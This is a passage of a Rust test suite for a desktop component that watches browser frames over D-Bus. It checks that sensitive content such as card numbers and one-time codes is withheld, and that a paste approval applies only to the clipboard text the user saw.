        let stop = controls::bus::page::watch(socket, std::process::id(), found).unwrap();
        let next = || heard.recv_timeout(Duration::from_secs(5)).unwrap();
        if !refused {
            assert_eq!(next(), Heard::Ready);
            assert!(!shouts || app.shout(), "nobody listened");
        }
        if refused || shouts {
            assert_eq!(next(), Heard::Unsure);
            assert_eq!(next(), Heard::Gone);
        }
        drop(stop);
    }
}

// Firefox loads the page for the next new tab in a frame that does not show.
#[test]
fn a_frame_that_does_not_show_may_load_for_longer() {
    use controls::bus::page::Heard;
    for shows in [false, true] {
        let app = fake::App::start((500, 400));
        app.browse("https://shop.example/", &[]);
        app.frames(&[None], true);
        if !shows {
            app.hide_frame();
        }
        let socket = app.socket.clone();
        let (tell, heard) = std::sync::mpsc::channel();
        let found = move |h| h == Heard::Ready || tell.send(h).is_ok();
        let socket = Box::new(move || Some(socket));
        let _stop = controls::bus::page::watch(socket, std::process::id(), found).unwrap();
        assert!(app.added("/page", "/frame"), "nobody listened");
        if shows {
            let next = heard.recv_timeout(Duration::from_secs(5));
            assert_eq!(next, Ok(Heard::Unsure));
            continue;
        }
        let early = heard.recv_timeout(Duration::from_secs(1));
        assert!(early.is_err(), "{early:?}");
        app.frames(&[Some("about:newtab")], true);
        let next = heard.recv_timeout(Duration::from_secs(5));
        assert_eq!(next, Ok(Heard::Sites(vec!["about:newtab".into()])));
    }
}

#[test]
fn a_listener_waits_for_an_app_that_joins_late() {
    use controls::bus::page::Heard;
    let mut app = fake::App::start((500, 400));
    app.leave();
    let socket = app.socket.clone();
    let address = format!("unix:path={}", socket.display());
    let (tell, heard) = std::sync::mpsc::channel();
    let found = move |heard| tell.send(heard).is_ok();
    let socket = Box::new(move || Some(socket));
    let _stop = controls::bus::page::watch(socket, std::process::id(), found).unwrap();
    let early = heard.recv_timeout(Duration::from_millis(300));
    assert!(early.is_err(), "it gave up: {early:?}");
    let builder = zbus::blocking::connection::Builder::address(address.as_str());
    let _late = builder.unwrap().build().unwrap();
    // It found the app: only then it asks the registry, which is gone.
    let next = || heard.recv_timeout(Duration::from_millis(1500));
    assert_eq!(next(), Ok(Heard::Unsure));
    assert_eq!(next(), Ok(Heard::Gone));
}

/// The clipboard can change between the yes and the key, for example by a
/// program in the terminal.
#[test]
fn a_yes_to_paste_is_for_one_clipboard() {
    let Some(mut a) = Attack::on("Terminal", "org.gnome.Console", "", &[]) else {
        return;
    };
    for swapped in [false, true] {
        a.look();
        a.w.data.state.copy_to_clipboard("ls".into());
        a.send(key("ctrl+shift+v"), None);
        let q = a.w.asked();
        assert!(q.contains("Paste this") && q.contains("\"ls\""), "{q}");
        a.w.press(true);
        if swapped {
            a.w.data.state.copy_to_clipboard("rm".into());
        }
        let done = if swapped {
            Outcome::Changed
        } else {
            Outcome::Done
        };
        assert_eq!(a.w.outcome(&mut a.h), done);
    }
}

// A closed frame inside a frame from an open site, as a frame with srcdoc
// can hold one. Firefox tells only about the outer frame.
#[test]
fn a_closed_frame_inside_a_frame_closes_the_window() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    let nest = [Some("about:srcdoc"), Some(KLARNA)];
    assert!(a.app.flash_all(&nest, true, ""), "nobody listened");
    a.stream(300);
    assert_eq!(a.pictures(2000, true), 0, "a picture after the flash");
    assert_eq!(a.w.question(), None);
}

// Firefox puts the page of another site into a frame a little later. A frame
// that goes before it has a page showed something that Core never read.
#[test]
fn a_frame_that_goes_before_its_page_comes_makes_the_page_unsure() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    let nest = [Some("about:srcdoc"), None];
    assert!(a.app.flash_all(&nest, true, ""), "nobody listened");
    a.stream(2000);
    let question = a.w.question().map(String::from);
    assert!(
        question
            .as_deref()
            .is_some_and(|q| q.contains("can't read all")),
        "{question:?}"
    );
}

// A page that adds more than Core reads, all the time, makes its pages
// unsure. Firefox then tells about a frame only after it showed it.
#[test]
fn a_page_that_adds_too_much_is_unsure() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    assert!(a.app.flood(2100), "nobody listened");
    a.stream(8000);
    let question = a.w.question().map(String::from);
    assert!(
        question
            .as_deref()
            .is_some_and(|q| q.contains("can't read all")),
        "{question:?}"
    );
    // Nobody listens any more, so the page sends nothing.
    assert!(!a.app.heard(), "the listener stayed");
    // And the connection that listened is closed, so the bus daemon keeps
    // no events for it.
    assert!(
        !a.app.asked_and_there(),
        "the listener's connection stayed open"
    );
}

// A read that takes too long makes the page unsure, and the listener keeps
// its place with the registry.
#[test]
fn a_slow_read_makes_the_page_unsure_and_keeps_the_listener() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    let slow = |value| fake::Control {
        path: fake::more(0),
        value,
        ..fake::button("Reviews", AREA)
    };
    // A long list that the app takes 600 ms to tell about.
    a.app.put(slow("wait 600"));
    assert!(a.app.added("/page", fake::more(0)), "nobody listened");
    a.stream(3000);
    let question = a.w.question().map(String::from);
    assert!(
        question
            .as_deref()
            .is_some_and(|q| q.contains("can't read all")),
        "{question:?}"
    );
    a.w.reply(true);
    a.app.put(slow(""));
    assert!(a.stream(1000) > 0, "no picture after the yes");
    // The browser still tells, and a closed frame still closes the window.
    assert!(a.app.heard(), "the registration went with the slow read");
    a.app.flash(KLARNA);
    a.stream(300);
    assert_eq!(a.pictures(2000, true), 0, "a picture after the flash");
}

// Core reads no reply over 32 KB. The rest of it stays in the connection, so
// everything after it would be missed.
#[test]
fn a_reply_that_is_too_long_makes_the_page_unsure() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    a.app.flash(&format!("{AD}?{}", "a".repeat(40_000)));
    a.stream(3000);
    let question = a.w.question().unwrap_or_default().to_owned();
    assert!(question.contains("can't read all"), "{question}");
    a.w.reply(true);
    assert!(a.stream(1000) > 0, "no picture after the yes");
    assert!(a.app.heard(), "nobody listens any more");
    a.app.flash(KLARNA);
    a.stream(300);
    assert_eq!(a.pictures(2000, true), 0, "a picture after the flash");
    // A long text asks, and hides no field after it. A card number closes the
    // window without a question.
    let field = |path, name, value| fake::Control {
        path,
        name,
        value,
        ..fake::field(79, AREA)
    };
    let text: &str = Box::leak("a".repeat(40_000).into_boxed_str());
    for card in [false, true] {
        let mut a = Attack::shop(&[fake::button("Photos", AREA)]).unwrap();
        let mut fields = vec![field("/field", "Notes", text)];
        fields.extend(card.then(|| field(fake::more(0), "Number", "4242 4242 4242 4242")));
        a.app.browse(SHOP, &fields);
        a.app.frames(&[], true);
        assert_eq!(a.stream(if card { 1500 } else { 4000 }), 0, "{card}");
        let question = a.w.question().unwrap_or_default();
        assert_eq!(question.contains("can't read all"), !card, "{question}");
        assert_eq!(a.pictures(500, true), 0, "{card}");
    }
}

// Core listens to four browsers and to 64 windows of each.
#[test]
fn a_window_that_nobody_listens_for_is_unsure() {
    for browsers in [true, false] {
        let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
            return;
        };
        a.app.frames(&[], true);
        assert!(a.stream(1000) > 0);
        a.w.data
            .state
            .live
            .session
            .as_mut()
            .unwrap()
            .crowd(browsers);
        a.stream(3000);
        let question = a.w.question().unwrap_or_default();
        assert!(
            question.contains("can't read all"),
            "{browsers}: {question}"
        );
    }
}

// While the listener is behind, pictures of the browser wait for it.
#[test]
fn pictures_wait_while_the_listener_is_behind() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    // Something that takes 380 ms to tell its role, which only the listener
    // reads. A read may take 400 ms, pictures wait after 250 ms.
    a.app.put(fake::Control {
        path: "/late",
        value: "wait 380",
        ..fake::button("", (0, 0, 60, 60))
    });
    assert!(a.app.added("/page", "/late"), "nobody listened");
    let times = a.stream_times(1500);
    let waiting =
        |t: &&Duration| (Duration::from_millis(270)..Duration::from_millis(370)).contains(*t);
    assert_eq!(times.iter().filter(waiting).count(), 0, "{times:?}");
    assert!(
        times.iter().any(|t| *t > Duration::from_millis(400)),
        "{times:?}"
    );
}

// A look can end after a picture was taken, while the listener still reads
// something older. That picture waits too.
#[test]
fn no_picture_passes_a_listener_that_is_behind() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    let window = a.window().to_string();
    let late = Instant::now().checked_sub(Duration::from_millis(300));
    for (since, sent) in [(late, false), (None, true)] {
        while a.h.next().is_some() {}
        let p = a.waiting();
        let core = &mut a.w.data.state;
        // Core has read the page after this picture, so only the listener
        // counts.
        let site = Some(vec![sites::Site::Host("shop.example".into())]);
        let now = crate::voice::monotonic_ns().unwrap();
        core.live.sites.learn(&window, "Page", site, now);
        let mut s = core.live.session.take().unwrap();
        s.late(since);
        s.publish(core, &p.tasks, p.picture, p.at_ns, p.fd).unwrap();
        core.live.session = Some(s);
        let frame = |m| matches!(m, ToHelper::Frame { .. });
        assert_eq!(std::iter::from_fn(|| a.h.next()).any(frame), sent);
    }
}

// Behind a tab preview Core wants to look again and again for some seconds. A
// look that can't even start may not keep Core from everything else.
#[test]
fn a_look_that_cannot_start_does_not_hold_up_core() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let window = a.window().to_string();
    let core = &mut a.w.data.state;
    core.live.session.as_mut().unwrap().reads.test_bus = None;
    let preview = |core: &mut WorkspaceCore| {
        let now = crate::voice::monotonic_ns().unwrap();
        let held = Some(vec![sites::Site::Held]);
        core.live.sites.learn(&window, "Page", held, now);
    };
    preview(core);
    paint(&a.p, &a.s, busy_page(1, "12"));
    a.w.pump(&mut a.p);
    a.w.data.state.live.metadata_changed();
    let mut longest = Duration::ZERO;
    let end = Instant::now() + Duration::from_millis(400);
    while Instant::now() < end {
        let start = Instant::now();
        a.w.turn();
        longest = longest.max(start.elapsed());
        std::thread::sleep(Duration::from_millis(1));
    }
    assert!(!a.w.session().waiting.is_empty(), "nothing had to wait");
    assert!(longest < Duration::from_secs(1), "{longest:?}");
    // The first question of a task looks too.
    let core = &mut a.w.data.state;
    core.live.approved.clear();
    preview(core);
    let start = Instant::now();
    a.w.handle(watch(2), false);
    assert!(start.elapsed() < Duration::from_secs(1));
    assert!(a.w.question().is_some());
}

#[test]
fn a_browser_that_quits_ends_its_watch() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    assert_eq!(a.w.session().watches.len(), 1);
    a.app.leave();
    a.w.until("the watch stayed", |w| w.session().watches.is_empty());
}

// One that Core could not keep up with is watched no more, but only a browser
// that still runs keeps its place.
#[test]
fn a_browser_that_core_lost_keeps_its_place_until_it_quits() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    let mut old = std::process::Command::new("true").spawn().unwrap();
    old.wait().unwrap();
    for (pid, left) in [(std::process::id(), 1), (old.id(), 0)] {
        let s = a.w.data.state.live.session.as_mut().unwrap();
        s.lose(pid);
        a.w.turn();
        assert_eq!(a.w.session().watches.len(), left);
    }
}

// A card number in a field for a phone number, codes with a name, codes in
// boxes of three, and card numbers with other spaces or dots.
#[test]
fn what_a_field_holds_in_more_shapes() {
    let field = |path, name, value| fake::Control {
        path,
        name,
        value,
        ..fake::field(79, AREA)
    };
    let tel = |path, name, value| fake::Control {
        link: "tel",
        ..field(path, name, value)
    };
    let more = fake::more;
    let cases: [(&str, Vec<fake::Control>, bool); 6] = [
        (
            "a card number in a field for a phone number",
            vec![tel("/field", "Credit card", "4242 4242 4242 4242")],
            false,
        ),
        (
            "a code with a name",
            vec![tel("/field", "SMS code", "481516")],
            false,
        ),
        (
            "a code in two boxes",
            vec![field(more(0), "", "481"), field(more(1), "", "516")],
            false,
        ),
        (
            "a card number with no-break spaces",
            vec![field(
                "/field",
                "Number",
                "4242\u{a0}4242\u{a0}4242\u{a0}4242",
            )],
            false,
        ),
        (
            "a card number with dots",
            vec![field("/field", "Number", "4242.4242.4242.4242")],
            false,
        ),
        (
            "a phone number",
            vec![tel("/field", "Phone", "+44 113 496 0000")],
            true,
        ),
    ];
    for (what, fields, open) in cases {
        let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
            return;
        };
        a.app.browse(SHOP, &fields);
        a.app.frames(&[], true);
        assert_eq!(a.stream(700) > 0, open, "{what}");
        assert_eq!(a.w.question(), None, "{what}");
    }
}
